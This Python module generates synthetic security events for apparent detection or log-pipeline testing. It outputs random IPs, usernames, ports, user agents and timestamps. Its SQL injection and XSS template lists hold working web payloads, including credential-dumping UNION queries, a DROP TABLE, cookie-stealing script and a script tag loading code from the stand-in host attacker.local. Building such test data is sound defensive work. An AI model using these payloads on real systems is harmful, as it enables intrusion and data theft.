"""
Dynamic random data generators for realistic security event generation.
Generates IPs, usernames, timestamps, ports, user agents, and payloads on the fly.
"""

from __future__ import annotations

import random
import string
from datetime import datetime, timedelta, timezone

# Realistic word pools for building dynamic usernames and hosts
FIRST_NAMES = [
    "alex", "jordan", "taylor", "morgan", "casey", "riley", "avery", "logan",
    "cameron", "sam", "jamie", "dakota", "reese", "quinn", "kendall", "skyler",
    "admin", "root", "devops", "svc_backup", "deploy", "guest", "testuser"
]

LAST_NAMES = [
    "smith", "johnson", "williams", "brown", "jones", "garcia", "miller",
    "davis", "rodriguez", "martinez", "hernandez", "lopez", "gonzalez", "wilson"
]

BROWSER_ENGINES = [
    ("Chrome", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36"),
    ("Firefox", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{v}.0) Gecko/20100101 Firefox/{v}.0"),
    ("Edge", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{v}.0.0.0 Safari/537.36 Edg/{v}.0.0.0"),
    ("Safari", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/{v}.0 Safari/605.1.15"),
]

COMMON_PORTS = [
    21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 993, 995, 1433,
    1521, 3306, 3389, 5432, 5900, 6379, 8000, 8080, 8443, 9000, 27017
]

SQLI_TEMPLATES = [
    "' OR 1=1 --",
    "' OR '1'='1' --",
    "admin' --",
    "1' UNION SELECT 1, @@version, user(), database() --",
    "1' UNION SELECT null, username, password FROM users --",
    "1'; DROP TABLE logs; --",
    "' OR 1=1#",
    "1' AND (SELECT 1 FROM (SELECT COUNT(*), CONCAT((SELECT DATABASE()), FLOOR(RAND(0)*2)) x FROM information_schema.tables GROUP BY x) a) --",
    "1' WAITFOR DELAY '0:0:5' --",
]

XSS_TEMPLATES = [
    "<script>alert('XSS-{rand}')</script>",
    "<img src=x onerror=alert(document.cookie)>",
    "<svg/onload=alert('XSS-{rand}')>",
    "\"><script src=http://attacker.local/payload.js></script>",
    "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
    "<iframe src=\"javascript:alert('XSS')\"></iframe>",
    "<body onload=alert('XSS')>",
]


def random_ipv4(private: bool = True) -> str:
    """Generate a random IPv4 address."""
    if private:
        prefix = random.choice(["10", "192.168", "172.16"])
        if prefix == "10":
            return f"10.{random.randint(0, 255)}.{random.randint(0, 255)}.{random.randint(1, 254)}"
        elif prefix == "192.168":
            return f"192.168.{random.randint(0, 255)}.{random.randint(1, 254)}"
        else:
            return f"172.16.{random.randint(0, 255)}.{random.randint(1, 254)}"
    # Public documentation / test subnet
    return f"198.51.100.{random.randint(1, 254)}"


def random_username() -> str:
    """Generate a realistic random username."""
    first = random.choice(FIRST_NAMES)
    if first in ("admin", "root", "devops", "deploy", "guest"):
        return first if random.random() < 0.5 else f"{first}_{random.randint(1, 99)}"
    last = random.choice(LAST_NAMES)
    sep = random.choice([".", "_", ""])
    num = str(random.randint(1, 999)) if random.random() < 0.3 else ""
    return f"{first}{sep}{last[:4]}{num}".lower()


def random_port() -> int:
    """Generate a random target port from common scanning ports."""
    return random.choice(COMMON_PORTS)


def random_user_agent() -> str:
    """Generate a dynamic browser User-Agent string."""
    browser, template = random.choice(BROWSER_ENGINES)
    v = random.randint(110, 130)
    return template.format(v=v)


def random_sqli_payload() -> str:
    """Generate a randomized SQL injection payload."""
    payload = random.choice(SQLI_TEMPLATES)
    # Inject slight randomness
    token = "".join(random.choices(string.ascii_lowercase, k=4))
    return payload.replace("logs", f"tbl_{token}")


def random_xss_payload() -> str:
    """Generate a randomized XSS injection payload."""
    payload = random.choice(XSS_TEMPLATES)
    token = "".join(random.choices(string.digits, k=4))
    return payload.replace("{rand}", token)


def random_recent_timestamp(minutes_back: int = 15, index: int = 0, total: int = 1) -> str:
    """
    Generate an ISO-8601 UTC timestamp in recent minutes,
    ordered chronologically across the batch.
    """
    now = datetime.now(timezone.utc)
    # Spread sequentially backwards from now
    fraction = index / max(total, 1)
    seconds_ago = int((1.0 - fraction) * minutes_back * 60)
    dt = now - timedelta(seconds=seconds_ago)
    return dt.isoformat()
